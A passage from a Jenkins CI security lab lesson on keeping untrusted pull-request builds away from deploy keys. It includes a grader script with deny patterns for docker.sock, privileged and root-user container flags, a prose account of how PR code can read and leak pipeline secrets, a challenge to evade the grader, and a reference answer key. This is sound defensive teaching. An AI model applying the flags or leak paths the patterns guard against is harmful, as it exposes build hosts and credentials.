import { docThuMuc, chay, duocDungJenkinsfileRieng } from './01-ban-do.mjs';

const ct = docThuMuc(process.argv[2] ?? 'ban-giao');
const main = chay(ct, 'main');
const pr = chay(ct, 'PR-7');
const tatCa = [...main.stages, ...pr.stages];
const hopDung = tatCa.filter((s) =&gt; s.a.loai !== 'may');
const laDeploy = (s) =&gt; s.lenh.includes('deploy-gia');
const ghim = (anh) =&gt; /:[&#92;w.-]+(@sha256:&#92;w+)?$/.test(anh) &amp;&amp; !anh.endsWith(':latest');
// Dockerfile: drop comment lines, join lines ending in &#92; before searching
const dockerfile = (s) =&gt; ct.doc(&#96;&#36;{s.a.dir ?? '.'}/Dockerfile&#96;)
  .replace(/^&#92;s*#.*$/gm, '').replace(/&#92;&#92;[ &#92;t]*&#92;r?&#92;n&#92;s*/g, ' ');
const cacAnhFrom = (d) =&gt; [...d.matchAll(/^FROM&#92;s+(?:--&#92;S+&#92;s+)*(&#92;S+)/gm)].map((m) =&gt; m[1]);
// curl: installed with apt-get, or the final image is a full (non -slim) node image that ships it
const coCurl = (d) =&gt; /&#92;bapt(-get)?&#92;s+(-&#92;S+&#92;s+)*install&#92;b[^&#92;n;&amp;|]*(?&lt;![&#92;w-])curl(?![&#92;w-])/.test(d)
  || /^node:&#92;d[&#92;d.]*-(bookworm|trixie)(@sha256:&#92;w+)?$/.test(cacAnhFrom(d).at(-1) ?? '');
const chuCache = (d) =&gt; /&#92;bchown&#92;s+(-&#92;S+&#92;s+)*(1000|node)(:(1000|node))?&#92;s+&#92;/npm-cache(?![&#92;w-])/.test(d);
const anhGhim = (s) =&gt; (s.a.loai === 'docker'
  ? ghim(s.a.image)
  : cacAnhFrom(dockerfile(s)).every(ghim));
const pod = yaml.load(ct.doc('ci/pod.yaml')).spec;
const congCu = pod.containers.filter((c) =&gt; c.name !== 'jnlp');

const TIEU_CHI = [
  [2, 'PR người lạ: không tự chọn máy, không khoá, không chạy trên controller', () =&gt;
    !duocDungJenkinsfileRieng(ct.doi.trust) &amp;&amp; !pr.hong &amp;&amp; pr.stages.some((s) =&gt; s.lenh.includes('ci/test.sh'))
    &amp;&amp; pr.stages.every((s) =&gt; !s.voiToi.length &amp;&amp; s.node.name !== 'built-in')],
  [1, 'built-in có 0 executor', () =&gt; ct.doi.nodes.find((n) =&gt; n.name === 'built-in')?.executors === 0],
  [1, 'main chạy hết; chỉ stage deploy ở máy deploy mới thấy khoá; PR không deploy', () =&gt;
    !main.hong &amp;&amp; main.stages.some((s) =&gt; laDeploy(s) &amp;&amp; s.node.labels.includes('deploy') &amp;&amp; s.voiToi.includes('deploy_key'))
    &amp;&amp; main.stages.every((s) =&gt; laDeploy(s) || !s.voiToi.length) &amp;&amp; !pr.stages.some(laDeploy)],
  [1, 'mọi ảnh build được ghim phiên bản', () =&gt; hopDung.length &gt; 0 &amp;&amp; hopDung.every(anhGhim)],
  [1, 'args không có docker.sock, privileged, root, mạng host', () =&gt;
    hopDung.length &gt; 0 &amp;&amp; tatCa.every((s) =&gt; !/docker&#92;.sock|--privileged|(-u|--user)[ =](root|0)&#92;b|--(network|net)[ =]host/.test(s.a.args))],
  [1, 'PR chạy trên máy dùng một lần, không chung volume với main', () =&gt;
    pr.stages.length &gt; 0 &amp;&amp; pr.stages.every((s) =&gt; s.node.ephemeral)
    &amp;&amp; !pr.stages.flatMap((s) =&gt; s.volume).some((v) =&gt; main.stages.flatMap((s) =&gt; s.volume).includes(v))],
  [1, 'smoke chạy trong ảnh CI tự viết: có curl, thư mục cache thuộc uid 1000', () =&gt; {
    const smoke = tatCa.filter((s) =&gt; s.lenh.includes('ci/smoke.sh'));
    return smoke.length &gt; 0 &amp;&amp; smoke.every((s) =&gt; s.a.loai === 'dockerfile'
      &amp;&amp; coCurl(dockerfile(s)) &amp;&amp; chuCache(dockerfile(s)));
  }],
  [1, 'pod: tắt token, không root, không privileged/hostPath, ảnh ghim', () =&gt;
    pod.automountServiceAccountToken === false &amp;&amp; pod.securityContext?.runAsUser &gt; 0
    &amp;&amp; !(pod.volumes ?? []).some((v) =&gt; v.hostPath) &amp;&amp; pod.containers.every((c) =&gt; !c.securityContext?.privileged)
    &amp;&amp; congCu.every((c) =&gt; ghim(c.image))],
  [1, 'pod: mọi container đủ request CPU, RAM và limit RAM; công cụ sống chờ; không đè jnlp', () =&gt;
    pod.containers.every((c) =&gt; c.resources?.requests?.cpu &amp;&amp; c.resources.requests.memory &amp;&amp; c.resources.limits?.memory)
    &amp;&amp; congCu.every((c) =&gt; c.command) &amp;&amp; pod.containers.every((c) =&gt; c.name !== 'jnlp' || (!c.command &amp;&amp; !c.args))],
];

let tong = 0;
TIEU_CHI.forEach(([diem, y, kiem], i) =&gt; {
  const dat = kiem();
  if (dat) tong += diem;
  console.log(&#96;&#36;{dat ? 'ĐẠT ' : 'HỎNG'} &#36;{i + 1}. (&#36;{dat ? diem : 0}/&#36;{diem}) &#36;{y}&#96;);
});
console.log(&#96;Tổng: &#36;{tong}/10&#96;);</code></pre>
<p>Run <code>node 02-cham.mjs ban-giao</code> on the untouched handover ("ĐẠT" = pass, "HỎNG" = fail, "Tổng" = total):</p>
<div class="out">HỎNG 1. (0/2) PR người lạ: không tự chọn máy, không khoá, không chạy trên controller
HỎNG 2. (0/1) built-in có 0 executor
HỎNG 3. (0/1) main chạy hết; chỉ stage deploy ở máy deploy mới thấy khoá; PR không deploy
HỎNG 4. (0/1) mọi ảnh build được ghim phiên bản
HỎNG 5. (0/1) args không có docker.sock, privileged, root, mạng host
HỎNG 6. (0/1) PR chạy trên máy dùng một lần, không chung volume với main
HỎNG 7. (0/1) smoke chạy trong ảnh CI tự viết: có curl, thư mục cache thuộc uid 1000
HỎNG 8. (0/1) pod: tắt token, không root, không privileged/hostPath, ảnh ghim
HỎNG 9. (0/1) pod: mọi container đủ request CPU, RAM và limit RAM; công cụ sống chờ; không đè jnlp
Tổng: 0/10</div>
<p>Know the limits. The grader relies on a simulation and text search. A dangerous flag written differently, hidden in a variable or inside an <code>sh</code> script slips through. The other way round, it may fail a correct spelling it does not know, such as setting the owner with <code>install -d -o node</code>. It does not check outbound network, nor the pod on a real cluster. 10/10 means "passes these nine checks", not "the fleet is secure".</p>

<h3>One line is not enough</h3>
<p>A beginner who hears "never build on the controller" first sets <code>built-in</code> to 0 executors and reports it done. The authoring machine tried exactly that single change:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — luật executor/label theo jenkins.io/doc/book/pipeline/syntax/

== push main
   TREO ở stage "Test": không còn executor trống phù hợp

== PR-7 của người lạ, không sửa Jenkinsfile
   TREO ở stage "Test": không còn executor trống phù hợp

== PR của người lạ có sửa Jenkinsfile
   tự chọn được máy: agent1[deploy_key]

== người đẩy được nhánh vào repo (hoặc tài khoản đó bị chiếm) sửa Jenkinsfile
   tự chọn được máy: agent1[deploy_key]
HỎNG 1. (0/2) PR người lạ: không tự chọn máy, không khoá, không chạy trên controller
ĐẠT  2. (1/1) built-in có 0 executor
HỎNG 3. (0/1) main chạy hết; chỉ stage deploy ở máy deploy mới thấy khoá; PR không deploy
HỎNG 4. (0/1) mọi ảnh build được ghim phiên bản
HỎNG 5. (0/1) args không có docker.sock, privileged, root, mạng host
HỎNG 6. (0/1) PR chạy trên máy dùng một lần, không chung volume với main
HỎNG 7. (0/1) smoke chạy trong ảnh CI tự viết: có curl, thư mục cache thuộc uid 1000
HỎNG 8. (0/1) pod: tắt token, không root, không privileged/hostPath, ảnh ghim
HỎNG 9. (0/1) pod: mọi container đủ request CPU, RAM và limit RAM; công cụ sống chờ; không đè jnlp
Tổng: 1/10</div>
<p>The controller is covered, but now the pipeline <strong>hangs</strong>: it holds the only seat of <code>agent1</code> and waits for that same seat. On a real Jenkins the build would wait until <code>timeout</code> cuts it. This is the self-lock you met in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">lesson 1.2</a>. Worse: if someone "fixes" it by adding executors to <code>agent1</code>, the PR's tests run right on the machine holding the deploy key.</p>

<h3>Three levels of hints: open one at a time</h3>
<p>Work for at least 20 minutes before reading level 1. After each level, go back and try.</p>
<p><strong>Level 1 — direction</strong></p>
<ul>
<li>Split code into two kinds: merged into <code>main</code>, and not merged. Which machine does each need? Which machine does deploying need?</li>
<li>For each machine ask: "if bad code runs here, what can it take and what can it leave behind?".</li>
<li>Does the pipeline need to hold one machine from start to finish?</li>
</ul>
<p><strong>Level 2 — where to look</strong></p>
<ul>
<li>If the pipeline holds no machine at the top, every stage asks for its own and gives the seat back when done.</li>
<li>Three kinds of machine need three labels. The one for unmerged code has no key and is single-use.</li>
<li>Files do not follow between stages on different machines: remember the save-and-restore step pair from lesson 3.1.</li>
<li>The CI Dockerfile must create the cache folder in advance and give it to the agent's uid.</li>
</ul>
<p><strong>Level 3 — close to the answer</strong></p>
<ul>
<li><code>agent none</code> at the top. Three stages: <code>when { not { branch 'main' } }</code> on label <code>untrusted</code>; <code>branch 'main'</code> on label <code>build</code>; deploy on label <code>deploy</code>.</li>
<li>Add <code>beforeAgent true</code> so Jenkins evaluates <code>when</code> before asking for a machine.</li>
<li><code>stash</code> the package in the build stage, <code>unstash</code> it in the deploy stage.</li>
<li>Change <code>trust</code> to the recommended level or <code>Nobody</code>.</li>
</ul>

<h3>Moving it to your real Jenkins</h3>
<p>A green grader is only halfway. The lab has one real agent, so to watch the pipeline take the right route, add the three labels <code>untrusted</code>, <code>build</code>, <code>deploy</code> to <code>agent1</code> (Manage Jenkins → Nodes → agent1 → Configure, keep label <code>linux</code>). <strong>This checks the route only, not isolation</strong>: isolation needs really separate machines. Remove the three labels afterwards if unused. Start the Docker daemon from lesson 3.1, then stand in <code>jgc-lab/labflow</code> with a clean Git tree:</p>
<pre><code class="language-bash">git switch -c moc-3
mkdir -p ci-agent
cp ../b34/loi-giai/Jenkinsfile Jenkinsfile        # or your own copy in ban-giao/
cp ../b34/loi-giai/ci-agent/Dockerfile ci-agent/Dockerfile
cp ../b34/ban-giao/ci/dong-goi.sh ../b34/ban-giao/ci/deploy-gia.sh ci/
cp ../b34/ban-giao/package-lock.json .
git add Jenkinsfile ci-agent ci package-lock.json
git commit -m "moc 3: agent Docker, tach may theo muc tin cay"
git push -u origin moc-3</code></pre>
<p>Open the Multibranch job <code>labflow-nhanh</code> (created in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">lesson 1.4</a>) and scan branches.</p>
<p><strong>Do not look for a Trust setting in this job; it has none.</strong> The job from lesson 1.4 uses a plain <strong>Git</strong> source pointing at a GitLab repo: that source sees branches only and creates no <code>PR-n</code> builds. The Trust setting discussed in this lab belongs to the GitHub Branch Source plugin; GitLab Branch Source also has a Trust setting (under <em>Discover merge requests from forks</em>), with differently named levels: Members, Trusted Members, Everyone, Nobody.</p>
<table><thead><tr><th>What to check</th><th>Can job <code>labflow-nhanh</code> check it?</th><th>How this lab checks it</th></tr></thead><tbody>
<tr><td>A branch other than <code>main</code> goes to the stage on label <code>untrusted</code></td><td>Yes</td><td>A real build of branch <code>moc-3</code></td></tr>
<tr><td>Whose Jenkinsfile a fork PR may use (Trust)</td><td>No</td><td>Simulation only (<code>trust</code> in <code>doi-agent.yaml</code>)</td></tr>
<tr><td><code>PR-n</code> builds, the <code>changeRequest</code> condition</td><td>No</td><td>Simulation only (the <code>PR-7</code> run)</td></tr>
</tbody></table>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins and pushes to no outside service) — on your machine you should see:</strong> on branch <code>moc-3</code> only the stage <code>Kiem ma chua gop</code> (check unmerged code) runs, the two <code>main</code> stages are skipped; the log shows the image being built from <code>ci-agent</code> and a container starting; test and smoke are green. If the build sits waiting, read the reason in Console Output: usually the <code>untrusted</code> label is missing. <strong>Done when:</strong> you have written the green build number into <code>docs/agent.md</code>.</p></div>

<h3>The attacker's view: where 10/10 is still open</h3>
<p>Three gaps the grader cannot close, which you must be able to explain.</p>
<ul>
<li><strong>Whoever can push a branch to the repo can still pick the machine.</strong> The last line of the solution's map (below) shows they can choose <code>agent-deploy</code>. A label is not a permission. The fence must sit outside the Jenkinsfile they can edit. How to build it is right below this list.</li>
<li><strong>The PR's Dockerfile is PR code too.</strong> <code>agent { dockerfile }</code> builds the image from the file in the workspace (working folder). A stranger who edits a <code>RUN</code> line gets their command executed while the daemon of <code>agent-pr</code> builds the image. So that machine must be single-use and hold nothing valuable.</li>
<li><strong>An image tag can change content.</strong> Pinning <code>node:22-bookworm-slim</code> beats <code>node</code>, but a tag can still move; a digest (hash of the image content) cannot, see <a href="/courses/docker/learn?lessonSlug=dk-3-2-tag-digest">Docker 3.2</a>. GitHub Actions had a real incident with the same kind of lesson: <code>tj-actions/changed-files</code> (CVE-2025-30066, March 2025) had code injected that exposed secrets in CI logs, and the advice drawn from it is to pin actions by SHA (commit identifier).</li>
</ul>
<p><strong>The fence around the deploy key.</strong> For brevity the solution keeps the deploy stage in the same multibranch pipeline, so it does not have this fence yet. A common trap is to turn the key into a credential (a secret Jenkins keeps for you) and put it in the folder of the multibranch job itself. A multibranch job is a folder holding the child jobs of every branch, so every branch can use that credential. Putting it in global (Jenkins-wide) scope does the same.</p>
<table><thead><tr><th>Credential placed in</th><th>Usable by the Jenkinsfile of any branch?</th></tr></thead><tbody>
<tr><td>Global</td><td>Yes</td></tr>
<tr><td>The multibranch job's folder, or a parent of it</td><td>Yes</td></tr>
<tr><td>A separate folder holding only the deploy job</td><td>No</td></tr>
</tbody></table>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">folder labflow-ci</span><span class="lz-v">The multibranch job: test and package. No deploy credential. People who push branches can edit the Jenkinsfile here.</span></div><div class="lz-layer"><span class="lz-k">folder labflow-deploy</span><span class="lz-v">A separate deploy job and the deploy credential. People who push branches cannot edit the job definition: its pipeline and deploy script come from a place they cannot write to.</span></div></div>
<p>Example: a teammate pushes branch <code>thu</code> with a Jenkinsfile that asks for the deploy key by its exact ID. With the key in <code>labflow-deploy</code>, that branch's child job does not find the credential and the build goes red. For the fence to work, do all of it: split deploy into its own job in its own folder; do not let people who push branches edit that job's definition; put the credential in that folder only; and remove the key file from <code>agent-deploy</code>, because while the file sits on the machine, a branch that picks label <code>deploy</code> can still read it. Also check who may trigger the deploy job and where it gets its package: hiding the key does not necessarily stop someone from triggering a deploy. A separate Jenkins for deploying is a stronger fence. Creating credentials is taught in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">lesson 4.2</a>.</p>
<p>Outbound network is not in these four files either. The machine running unmerged code should still reach only the destinations it needs, as you did in lesson 3.3.</p>

<h3>What about cuongthai.com</h3>
<p>cuongthai.com builds its Docker images on a home machine; the VPS (rented virtual server) only pulls and swaps them; GitHub Actions only runs lint and typecheck. One person, one deploy path: three machine groups are not needed yet. But one lesson of this lab has had a real price there. On 18 August 2026 the backend image was built with the wrong Dockerfile (an Alpine/musl base while the Prisma engine was the glibc build): build green, push green, swap green, then the backend restarted over and over and the API returned 502 for about seven minutes. The link to this lab: green tests inside the <code>ci-agent</code> image only say the code runs <em>inside the CI image</em>. The image you actually run is another one, from another Dockerfile, and must be checked on its own. Several machine groups become worth building when outsiders send PRs, or several teams share one build system.</p>

<h3>How companies do it</h3>
<ul>
<li>The list of machines, labels and plugins is run by whoever operates Jenkins; project teams request a label rather than adding it themselves.</li>
<li>CI Dockerfiles and pod templates live in the repo or a shared repo and change through review like code.</li>
<li>PR machines are separate from release machines; production keys are out of reach of PR build jobs.</li>
<li>Interns are often given: "the build is stuck in the queue", "the pipeline went red after an image change", "move this job to a Docker agent". Do not add <code>docker.sock</code> or point a label at the deploy machine just to turn it green; ask the owner first.</li>
</ul>

<h3>What interviewers ask</h3>
<p><strong>1. (Intern/fresher) "The agent is online but the build sits in the queue. What do you check?"</strong></p>
<p><em>Model answer:</em> read the waiting reason; check that some machine carries the label, that it has a free executor, and whether the pipeline holds one seat while asking for another. <em>Follow-up:</em> "why is adding executors not always right?" Because it may let two jobs that must not share a machine run together. <em>Common mistake:</em> restarting Jenkins before reading.</p>
<p><strong>2. (Intern/fresher) "It runs in a container, so what can bad code still do?"</strong></p>
<p><em>Model answer:</em> read the build's environment variables, <strong>including credentials granted to the stage</strong>; read and write the workspace, write into cache volumes, call the network; with <code>docker.sock</code> or privileged it reaches the whole machine. Environment variables come first: the Docker Pipeline plugin passes the build's variables into the container, so a secret the pipeline injects into the stage (with <code>environment</code> or <code>withCredentials</code>) is right there inside. One <code>env</code> line in a test script reads it, and the network carries it away. Jenkins masking secrets as <code>****</code> in the log does not stop code from reading the value. So <strong>do not grant credentials to a stage that runs unmerged code</strong>. <em>Follow-up:</em> "who decides the <code>docker run</code> flags?" Whoever writes <code>args</code> in the Jenkinsfile. <em>Common mistake:</em> treating a container like a virtual machine, or assuming a container cannot see the pipeline's secrets.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">The stage gets a credential</span><span class="lz-d">The value becomes a build environment variable.</span></div><div class="lz-step"><span class="lz-k">2</span><span class="lz-t">It follows into the container</span><span class="lz-d">Docker Pipeline forwards it to the commands run inside.</span></div><div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Unmerged code reads and sends it</span><span class="lz-d">No docker.sock or privileged needed.</span></div></div>
<p><strong>3. (1–2 years) "Why <code>agent none</code> for this pipeline?"</strong></p>
<p><em>Model answer:</em> each phase needs a different kind of machine; holding none at the top avoids locking your own executor and keeps each phase in its zone. <em>Follow-up:</em> "what do you lose?" The shared workspace, so you need <code>stash</code> or an artifact (saved output file); each machine request may mean waiting. <em>Common mistake:</em> forgetting files do not move between machines by themselves.</p>
<p><strong>4. (3+ years) "Your pipeline sends unmerged code to separate machines. Is that enough?"</strong></p>
<p><em>Model answer:</em> no. Conditions and labels live in a file that trusted people can edit; you need fences in settings: credential scope, limits on which jobs reach which node, outbound network, review. <em>Follow-up:</em> "which fence still stands if an account with write access is taken over?" The ones outside the repo. <em>Common mistake:</em> relying entirely on <code>when</code>.</p>

<h3>🛠 Project milestone 3: a Docker agent for your topic</h3>
<p>In <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-8-bat-dau-tai-day">lesson 0.8</a> you chose a topic for the course-long project. This milestone moves the Jenkinsfile of milestone 2 into a Docker agent that you describe yourself.</p>
<table><thead><tr><th>Topic</th><th>Suggested CI image</th><th>Cache worth keeping</th></tr></thead><tbody>
<tr><td>LabFlow API</td><td><code>node:22-bookworm-slim</code> plus <code>curl</code></td><td>npm download cache</td></tr>
<tr><td>SDN302 project API</td><td>Node 22; add the system packages your tests need</td><td>npm cache</td></tr>
<tr><td>Spring Boot service</td><td><code>maven:3.9.9-eclipse-temurin-21</code>, with the library folder created in advance</td><td>Maven local repository</td></tr>
<tr><td>Next.js web</td><td>Node 22; measure build memory before setting a limit</td><td>npm cache</td></tr>
<tr><td>React Native (MMA301)</td><td>Node 22 for lint and test; no app build at this milestone</td><td>npm cache</td></tr>
<tr><td>Your own topic</td><td>The official image of your language, pinned</td><td>The library download folder</td></tr>
</tbody></table>
<p>A note on Trust: if your job uses a plain Git source like <code>labflow-nhanh</code>, this milestone checks only the route taken by branches, not Trust or fork PRs (see "Moving it to your real Jenkins"). Write that into the "not really isolated yet" paragraph.</p>
<p><strong>What to submit</strong> (branch <code>moc-3</code> of your project repo):</p>
<ul>
<li><code>ci-agent/Dockerfile</code> and a <code>Jenkinsfile</code> using <code>agent { dockerfile }</code>.</li>
<li><code>docs/agent.md</code> with a three-row table (unmerged code, <code>main</code> build, deploy), each row stating: machine or label, image, visible keys, volumes, allowed destinations.</li>
<li>A short "not really isolated yet" paragraph, for example "all three labels sit on one machine".</li>
</ul>
<div class="callout ok"><p><strong>Done when:</strong> the build runs in an image built from your Dockerfile and is green twice in a row; no <code>args</code> flag is on the banned list of requirement 5; the image is pinned; the key column of the "unmerged code" row is empty; no file holds a secret value.</p></div>
<p>To change or re-register your final project topic, write it at the top of <code>docs/agent.md</code> with the reason.</p>

<h3>🚀 Extra challenges</h3>
<ul>
<li>Can the grader be fooled? Hide <code>docker.sock</code> so that you still get 10/10, then write another check that catches it.</li>
<li>Add an <code>onlyJobs</code> field for the deploy machine in <code>doi-agent.yaml</code> and teach <code>01-ban-do.mjs</code> that other jobs cannot choose it. State clearly: on a real Jenkins, what plays the role of that fence?</li>
<li>Run <code>Jenkinsfile.k8s</code> (in the solution) on the kind cluster of lesson 3.2, and work out how many of the new pods that lesson's namespace quota allows at once.</li>
</ul>

<h3>✅ Reference solution (read only after you finish)</h3>
<p>This is one solution, not the only one. Save the files into <code>b34/loi-giai/</code> keeping the subfolders.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">built-in (0 executors)</span><span class="lz-v">Coordinates and holds Jenkins data. Runs no build command.</span></div><div class="lz-layer"><span class="lz-k">agent-pr (untrusted)</span><span class="lz-v">Unmerged code. Single-use, no key, no shared volume.</span></div><div class="lz-layer"><span class="lz-k">agent-build (build)</span><span class="lz-v">Code merged into main. Has its own cache volume.</span></div><div class="lz-layer"><span class="lz-k">agent-deploy (deploy)</span><span class="lz-v">Holds the deploy key. Only takes the built package and deploys.</span></div></div>
<p><code>loi-giai/Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent none
  options {
    timeout(time: 15, unit: 'MINUTES')
    disableConcurrentBuilds()
  }
  stages {
    stage('Kiem ma chua gop') {
      when {
        beforeAgent true
        not { branch 'main' }
      }
      agent {
        dockerfile {
          dir 'ci-agent'
          label 'untrusted'
        }
      }
      steps {
        sh 'npm ci'
        sh './ci/test.sh'
        sh './ci/smoke.sh'
      }
    }
    stage('Kiem va dong goi main') {
      when {
        beforeAgent true
        branch 'main'
      }
      agent {
        dockerfile {
          dir 'ci-agent'
          label 'build'
          args '-v labflow-npm-main:/npm-cache'
        }
      }
      environment {
        npm_config_cache = '/npm-cache'
      }
      steps {
        sh 'npm ci'
        sh './ci/test.sh'
        sh './ci/smoke.sh'
        sh './ci/dong-goi.sh'
        stash name: 'goi', includes: 'dist/*.tgz'
      }
    }
    stage('Deploy staging') {
      when {
        beforeAgent true
        branch 'main'
      }
      agent { label 'deploy' }
      environment {
        DICH = 'staging'
      }
      steps {
        unstash 'goi'
        sh './ci/deploy-gia.sh'
      }
    }
  }
}</code></pre>
<p><code>loi-giai/ci-agent/Dockerfile</code>, <code>loi-giai/doi-agent.yaml</code>, <code>loi-giai/ci/pod.yaml</code>:</p>
<pre><code class="language-text">FROM node:22-bookworm-slim
RUN apt-get update &#92;
 &amp;&amp; apt-get install -y --no-install-recommends curl &#92;
 &amp;&amp; rm -rf /var/lib/apt/lists/*
RUN mkdir -p /npm-cache &amp;&amp; chown 1000:1000 /npm-cache</code></pre>
<pre><code class="language-yaml"># Fleet record of this lab. A format INVENTED for this lesson, NOT JCasC.
trust: From users with Admin or Write permission
nodes:
  - name: built-in
    executors: 0
    labels: [built-in]
    docker: false
    ephemeral: false
    secrets: [master.key, credentials.xml]
  - name: agent-pr
    executors: 1
    labels: [untrusted]
    docker: true
    ephemeral: true
    secrets: []
  - name: agent-build
    executors: 1
    labels: [build]
    docker: true
    ephemeral: false
    secrets: []
  - name: agent-deploy
    executors: 1
    labels: [deploy]
    docker: false
    ephemeral: false
    secrets: [deploy_key]</code></pre>
<pre><code class="language-yaml">apiVersion: v1
kind: Pod
spec:
  automountServiceAccountToken: false
  securityContext:
    runAsUser: 1000
  containers:
    - name: jnlp
      resources:
        requests: { cpu: 100m, memory: 256Mi }
        limits: { memory: 512Mi }
    - name: node
      image: node:22-bookworm
      command: ["sleep"]
      args: ["99d"]
      resources:
        requests: { cpu: 500m, memory: 512Mi }
        limits: { memory: 1Gi }</code></pre>
<p>The Jenkinsfile for a cluster, <code>loi-giai/Jenkinsfile.k8s</code> (not graded; it only tests, with no zones):</p>
<pre><code class="language-text">pipeline {
  agent {
    kubernetes {
      yamlFile 'ci/pod.yaml'
      defaultContainer 'node'
    }
  }
  stages {
    stage('Test') {
      steps {
        sh 'npm ci'
        sh './ci/test.sh'
        sh './ci/smoke.sh'
      }
    }
  }
}</code></pre>
<p>(Not run on a real Jenkins, Docker or cluster in this lesson.) A few choices worth explaining:</p>
<ul>
<li>"Unmerged" is written as <code>not { branch 'main' }</code>, so feature branches and PRs both go to the untrusted zone.</li>
<li>The untrusted zone deliberately has <strong>no cache</strong>. With a volume, an earlier PR could write what a later PR reads. Being slower is an acceptable price.</li>
<li>Smoke uses the same image as test, because the bare <code>-slim</code> image has no <code>curl</code>.</li>
<li>The fake key is still a file on the deploy machine. That is an intermediate step; chapter 4 moves it into the credential store.</li>
</ul>
<p>The solution's map, run on the authoring machine:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — luật executor/label theo jenkins.io/doc/book/pipeline/syntax/

== push main
   Kiem va dong goi main -&gt; agent-build (trong container)
      khoá với tới: không | volume: labflow-npm-main
   Deploy staging -&gt; agent-deploy (thẳng trên máy)
      khoá với tới: deploy_key

== PR-7 của người lạ, không sửa Jenkinsfile
   Kiem ma chua gop -&gt; agent-pr (trong container)
      khoá với tới: không

== PR của người lạ có sửa Jenkinsfile
   bản sửa bị bỏ qua: dùng Jenkinsfile của nhánh đích (script trong ci/ vẫn là của PR)

== người đẩy được nhánh vào repo (hoặc tài khoản đó bị chiếm) sửa Jenkinsfile
   tự chọn được máy: agent-pr[không khoá] agent-build[không khoá] agent-deploy[deploy_key]</div>
<p>And the grader:</p>
<div class="out">ĐẠT  1. (2/2) PR người lạ: không tự chọn máy, không khoá, không chạy trên controller
ĐẠT  2. (1/1) built-in có 0 executor
ĐẠT  3. (1/1) main chạy hết; chỉ stage deploy ở máy deploy mới thấy khoá; PR không deploy
ĐẠT  4. (1/1) mọi ảnh build được ghim phiên bản
ĐẠT  5. (1/1) args không có docker.sock, privileged, root, mạng host
ĐẠT  6. (1/1) PR chạy trên máy dùng một lần, không chung volume với main
ĐẠT  7. (1/1) smoke chạy trong ảnh CI tự viết: có curl, thư mục cache thuộc uid 1000
ĐẠT  8. (1/1) pod: tắt token, không root, không privileged/hostPath, ảnh ghim
ĐẠT  9. (1/1) pod: mọi container đủ request CPU, RAM và limit RAM; công cụ sống chờ; không đè jnlp
Tổng: 10/10</div>
<p>The lesson's YAML files were read back with <code>js-yaml</code>, and the shell scripts passed through the real <code>shellcheck</code>:</p>
<div class="out">ban-dau/doi-agent.yaml: đọc được; khoá cấp cao: trust, nodes
ban-dau/ci/pod.yaml: đọc được; khoá cấp cao: apiVersion, kind, spec
loi-giai/doi-agent.yaml: đọc được; khoá cấp cao: trust, nodes
loi-giai/ci/pod.yaml: đọc được; khoá cấp cao: apiVersion, kind, spec
shellcheck 5 script: 0 cảnh báo</div>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Make a scratch folder: <code>rm -rf thu &amp;&amp; cp -R ban-giao thu &amp;&amp; cp -R loi-giai/. thu/</code>. In <code>thu/Jenkinsfile</code> change <code>label 'untrusted'</code> to <code>label 'build'</code>. Guess which criterion you lose, then run <code>node 02-cham.mjs thu</code>.</li>
<li>Copy the solution again (the command in step 1), change <code>trust</code> in <code>thu/doi-agent.yaml</code> to <code>Everyone</code>. Run both the grader and the map.</li>
<li>Copy the solution again, change <code>agent none</code> to <code>agent { label 'build' }</code>. Guess what happens to the <code>main</code> run.</li>
<li>If you have Docker, type these one by one to see that "a new container" differs from "a new machine":
<pre><code class="language-bash">docker run --rm node:22-bookworm-slim sh -c 'echo dau-vet &gt; /tmp/dau'
docker run --rm node:22-bookworm-slim sh -c 'cat /tmp/dau || echo sach'
docker run --rm -v jgc34-thu:/giu node:22-bookworm-slim sh -c 'echo dau-vet &gt; /giu/dau'
docker run --rm -v jgc34-thu:/giu node:22-bookworm-slim cat /giu/dau
docker volume rm jgc34-thu</code></pre></li>
<li>Write three sentences for your mentor: where the handover is most dangerous, what you fixed, what is still open.</li>
</ol><p><strong>Done when:</strong> step 1 prints <code>Tổng: 9/10</code> (criterion 6 lost); step 2 prints <code>Tổng: 8/10</code> and the map shows the stranger can choose <code>agent-deploy</code>; step 3 the map reports TREO (hang) for the <code>main</code> run and the score is <code>9/10</code>. Step 4 (if done): the second command reports a missing file and then prints <code>sach</code>, the fourth prints <code>dau-vet</code>.</p></div>
<p>The first three steps were tried on the authoring machine. Step 4 was not run in this lesson (the authoring machine does not use Docker); what to expect is under "Done when".</p>

<h3>🗂 Key terms</h3>
<div class="kv-grid"><div class="kv"><span class="k">Executor</span><span class="v">Each executor runs one job; with none free, work waits.</span></div><div class="kv"><span class="k">Label</span><span class="v">How a Jenkinsfile picks a machine; not a permission.</span></div><div class="kv"><span class="k">Ephemeral agent</span><span class="v">Created for one build, then deleted.</span></div><div class="kv"><span class="k">Trust</span><span class="v">Decides whose Jenkinsfile a fork PR may use.</span></div><div class="kv"><span class="k">docker.sock</span><span class="v">Mounting it into a build grants very large power on the machine.</span></div><div class="kv"><span class="k">Pod template</span><span class="v">Describes the pod Jenkins creates for a build.</span></div><div class="kv"><span class="k">Rubric</span><span class="v">A list of criteria with points; here it is a program.</span></div></div>

<h3>📌 Summary</h3>
<ul>
<li>The first question for every stage: which machine, which flags, what is worth taking there.</li>
<li>Holding an executor at the top and asking for more can push work onto the controller or hang the pipeline.</li>
<li>A PR does not need to touch the Jenkinsfile: scripts and Dockerfiles in the repo are already its code.</li>
<li>A new container is not a new machine; volumes and the host remain.</li>
<li>Labels and <code>when</code> choose the route; permissions must live outside files contributors can edit.</li>
<li>A grader's 10/10 speaks only about what it checks.</li>
</ul>

<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
